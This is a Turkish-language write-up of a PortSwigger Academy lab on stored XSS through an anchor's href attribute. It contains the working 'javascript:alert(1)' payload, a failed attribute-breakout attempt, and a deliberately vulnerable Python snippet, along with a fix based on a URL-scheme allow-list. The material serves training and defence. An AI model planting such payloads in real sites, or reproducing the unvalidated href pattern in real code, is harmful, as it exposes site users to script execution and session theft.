---
title: "Stored XSS into anchor href attribute with double quotes HTML-encoded"
short_title: "Stored XSS · anchor href"
slug: stored-xss-anchor-href
order: 12
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/contexts/lab-href-attribute-double-quotes-html-encoded"
category: "Cross-Site Scripting"
difficulty: "Apprentice"
tags: [xss, stored-xss, owasp-a03]
description: "Yorum formundaki web sitesi alanı bir bağlantının href özniteliğine yazılıyor; çift tırnak kodlansa da javascript: protokolü engellenmediğinden tıklama ile kod çalıştırılabiliyor."
tldr:
  vuln: "Yorum formundaki `website` alanında stored XSS (href öznitelik bağlamı)"
  impact: "Yorumcunun adına tıklayan her kullanıcının tarayıcısında keyfi JavaScript çalıştırma"
  root_cause: "href özniteliğine yazılan URL'de şema doğrulaması yapılmıyor; `javascript:` protokolüne izin veriliyor"
  fix: "URL şemasını sunucu tarafında izin listesiyle doğrulama (yalnızca `http`/`https`)"
---

## Senaryo

Blog uygulamasının yorum özelliği, her yorumcunun isteğe bağlı bir web sitesi adresi girmesine izin veriyor. Hedef, `alert` fonksiyonunu tetikleyen bir stored XSS saldırısı gerçekleştirmek.

## Keşif

Yorum formu gönderildiğinde web sitesi alanı da isteğe dahil ediliyor:

```http
POST /post/comment HTTP/2
Host: <lab-id>.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

csrf=<token>&postId=1&comment=test&name=attacker&email=a@b.com&website=https://example.com
```

Yorum sayfada gösterildiğinde yorumcunun adı bir bağlantı oluyor:

```html
<a id="author" href="https://example.com">attacker</a>
```

`website` alanındaki değer doğrudan `href` özniteliğine yazılıyor.

## Analiz

Çift tırnak (`"`) HTML varlığına (`&quot;`) dönüştürülüyor; bu nedenle öznitelikten çıkmak mümkün değil:

```text
website: "onmouseover="alert(1)
```

```html
<a id="author" href="&quot;onmouseover=&quot;alert(1)">attacker</a>
```

Ancak `href` özniteliği yalnızca `http`/`https` URL'leri kabul etmez. Tarayıcılar `href` değerinde `javascript:` protokolünü de destekler. Kullanıcı bağlantıya tıkladığında tarayıcı URL'e gitmek yerine `javascript:` sonrasındaki kodu çalıştırır.

## İstismar

Yorum formunda web sitesi alanına şu değer girilir:

```text
javascript:alert(1)
```

Yorum kaydedildikten sonra sayfada oluşan HTML:

```html
<a id="author" href="javascript:alert(1)">attacker</a>
```

Herhangi bir kullanıcı yorumcunun adına tıkladığında `alert(1)` çalışır.

> **NOT** Bu saldırı kullanıcı etkileşimi (tıklama) gerektirir. Otomatik tetikleme olmadığından etki, HTML gövdesi bağlamındaki stored XSS'e göre biraz düşüktür; yine de `javascript:` URI'ler yoluyla oturum çalma dahil tüm XSS etkileri gerçekleştirilebilir.
{: .note }

## Kök neden

Sunucu, `website` alanını `href` özniteliğine yazarken çift tırnağı kodlayarak öznitelik bağlamından çıkışı engelliyor; ancak **URL şemasını doğrulamıyor**. `javascript:`, `data:` gibi kod çalıştırabilen protokollere izin veriliyor.

```python
# Zafiyetli: şema kontrolü yok
website = html_encode_quotes(user_input)
html = f'<a href="{website}">{name}</a>'
```

## Düzeltme

`href` özniteliğine yazılan URL'nin şeması sunucu tarafında bir izin listesiyle doğrulanmalı:

```python
from urllib.parse import urlparse

def safe_url(url):
    parsed = urlparse(url)
    if parsed.scheme not in ('http', 'https', ''):
        return '#'
    return url

website = html_encode_quotes(safe_url(user_input))
html = f'<a href="{website}">{name}</a>'
```

Ek savunma katmanları:

- **Content Security Policy** `script-src` yönergesi `javascript:` URI'lerden çalışan kodları engelleyebilir; ancak tarayıcı desteği farklılık gösterir.
- Kullanıcı tarafından sağlanan URL'ler `rel="noopener noreferrer"` ile işaretlenmeli.

## Çıkarımlar

- XSS yalnızca yeni HTML etiketi enjekte etmek değildir. `href`, `src`, `action` gibi URL kabul eden özniteliklerde `javascript:` protokolü ayrı bir saldırı vektörü oluşturur.
- Çift tırnağı kodlamak öznitelik bağlamından çıkışı engeller ama bağlam içindeki tehlikeli değerleri (ör. `javascript:`) durdurmaz. Doğru savunma bağlama özeldir.
- Gerçek dünyada profil URL'leri, sosyal medya bağlantıları ve yorum web sitesi alanları bu zafiyete sıkça rastlanan noktalardır.
